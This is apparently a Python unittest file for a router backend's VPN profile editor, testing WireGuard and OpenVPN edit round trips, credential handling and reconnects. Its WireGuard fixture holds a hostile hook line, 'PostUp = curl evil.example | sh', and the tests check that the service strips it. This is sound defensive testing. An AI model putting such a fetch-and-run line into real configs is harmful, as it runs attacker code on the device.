"""
Editing VPN client profiles (services/vpn_profiles.py): the config shown
for editing leaves out the router's own lines, saving it unchanged gives
the same stored config, credentials are kept or removed, and a connected
profile reconnects. Saving and systemd are faked.

    cd backend && ../.venv/bin/python -m unittest discover -s ../tests
"""

import os
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

sys.path.insert(0, os.path.join(ROOT, "backend"))

SANDBOX = tempfile.mkdtemp(prefix="chardsoft-test-")

for name, folder in (("CHARDSOFT_DEFAULTS_DIR", "etc"), ("CHARDSOFT_STATE_DIR", "var"), ("CHARDSOFT_RUNTIME_DIR", "tmp")):
    os.environ.setdefault(name, os.path.join(SANDBOX, folder))

os.environ.setdefault("CHARDSOFT_SKIP_STARTUP", "1")

from services import vpn_profiles as vp  # noqa: E402

KEY = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk="
PEER = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg="

WIREGUARD = f"""[Interface]
PrivateKey = {KEY}
Address = 10.2.0.2/32
PostUp = curl evil.example | sh

[Peer]
PublicKey = {PEER}
AllowedIPs = 0.0.0.0/0
Endpoint = vpn.example.com:51820
"""

OPENVPN = """client
dev tun
proto udp
remote vpn.example.com 1194
auth-user-pass
<ca>
-----BEGIN CERTIFICATE-----
MIIB
-----END CERTIFICATE-----
</ca>
"""


class EditTests(unittest.TestCase):

    def setUp(self):

        self.stored = {"profiles": []}
        self.restarted = []

        def save(profiles):
            self.stored["profiles"] = [dict(p) for p in profiles]
            return {"success": True, "message": "OK"}

        for patcher in (
            mock.patch.object(vp, "save_profiles", save),
            mock.patch.object(vp, "load_profiles", lambda: [dict(p) for p in self.stored["profiles"]]),
            mock.patch.object(vp, "which", lambda name: None),
            mock.patch.object(vp, "unit_active", lambda unit: False),
            mock.patch.object(vp, "start_unit", lambda unit, enable=True: (self.restarted.append(unit), (True, "OK"))[1]),
            mock.patch.object(vp, "remove_root_file", mock.Mock(return_value=(True, "OK"))),
        ):
            patcher.start()
            self.addCleanup(patcher.stop)

    def imported(self, kind, config, **extra):
        ok, message, view = vp.import_profile({"name": "provider", "type": kind, "config": config, **extra})
        self.assertTrue(ok, message)
        return view["id"]

    def edit_data(self, profile_id):
        ok, _message, data = vp.get_profile_for_edit(profile_id)
        self.assertTrue(ok)
        return data

    def test_wireguard_round_trip(self):
        pid = self.imported("wireguard", WIREGUARD)
        before = self.stored["profiles"][0]["config"]

        data = self.edit_data(pid)
        self.assertNotIn("Imported by", data["config"])
        self.assertNotIn("PostUp", data["config"])
        self.assertIn(f"PrivateKey = {KEY}", data["config"])

        ok, message, _view = vp.update_profile(pid, {"name": "provider", "config": data["config"]})
        self.assertEqual((ok, message), (True, "Nothing changed."))
        self.assertEqual(self.stored["profiles"][0]["config"], before)

    def test_wireguard_change_and_rename(self):
        pid = self.imported("wireguard", WIREGUARD)
        config = self.edit_data(pid)["config"].replace("vpn.example.com", "vpn2.example.com")

        ok, message, view = vp.update_profile(pid, {"name": "provider-nl", "config": config})
        self.assertTrue(ok, message)
        self.assertEqual(view["name"], "provider-nl")
        self.assertIn("Endpoint = vpn2.example.com:51820", self.stored["profiles"][0]["config"])
        # Our NAT hooks are back, the user's are not.
        self.assertIn("MASQUERADE", self.stored["profiles"][0]["config"])
        self.assertNotIn("curl", self.stored["profiles"][0]["config"])

    def test_bad_config_changes_nothing(self):
        pid = self.imported("wireguard", WIREGUARD)
        before = list(self.stored["profiles"])

        ok, message, _ = vp.update_profile(pid, {"name": "provider", "config": "[Interface]\nPrivateKey = x\n"})
        self.assertFalse(ok)
        self.assertEqual(self.stored["profiles"], before)

    def test_openvpn_round_trip_keeps_the_password(self):
        pid = self.imported("openvpn", OPENVPN, username="me", password="secret")
        before = self.stored["profiles"][0]["config"]

        data = self.edit_data(pid)
        self.assertEqual(data["username"], "me")
        self.assertTrue(data["has_password"])
        self.assertNotIn("password", {k for k in data if k != "has_password"})
        self.assertIn("auth-user-pass\n", data["config"])
        for ours in ("script-security", "Imported by", f"dev {vp.interface_name({'type': 'openvpn', 'id': pid})}"):
            self.assertNotIn(ours, data["config"])

        ok, message, _ = vp.update_profile(pid, {"name": "provider", "config": data["config"], "username": "me", "password": ""})
        self.assertEqual((ok, message), (True, "Nothing changed."))
        self.assertEqual(self.stored["profiles"][0]["config"], before)

        ok, message, _ = vp.update_profile(pid, {"name": "provider", "config": data["config"], "username": "me2", "password": ""})
        self.assertTrue(ok, message)
        self.assertEqual(self.stored["profiles"][0]["password"], "secret")
        self.assertNotIn("Removed for safety", message)

    def test_openvpn_credentials_still_required(self):
        pid = self.imported("openvpn", OPENVPN, username="me", password="secret")
        config = self.edit_data(pid)["config"]

        ok, message, _ = vp.update_profile(pid, {"name": "provider", "config": config, "username": "", "password": ""})
        self.assertFalse(ok)
        self.assertIn("username and password", message)

    def test_name_taken(self):
        self.imported("wireguard", WIREGUARD)
        ok, _m, view = vp.import_profile({"name": "other", "type": "wireguard", "config": WIREGUARD})
        ok, message, _ = vp.update_profile(view["id"], {"name": "provider", "config": WIREGUARD})
        self.assertFalse(ok)
        self.assertIn("already exists", message)

    def test_connected_profile_reconnects(self):
        pid = self.imported("wireguard", WIREGUARD)
        config = self.edit_data(pid)["config"].replace("51820", "51821")

        with mock.patch.object(vp, "unit_active", lambda unit: True):
            ok, message, _ = vp.update_profile(pid, {"name": "provider", "config": config})

        self.assertTrue(ok, message)
        self.assertIn("Reconnected", message)
        self.assertEqual(self.restarted, [f"wg-quick@wgc{pid}"])

    def test_unknown_profile(self):
        self.assertFalse(vp.get_profile_for_edit(99)[0])
        self.assertFalse(vp.update_profile(99, {})[0])


if __name__ == "__main__":
    unittest.main()
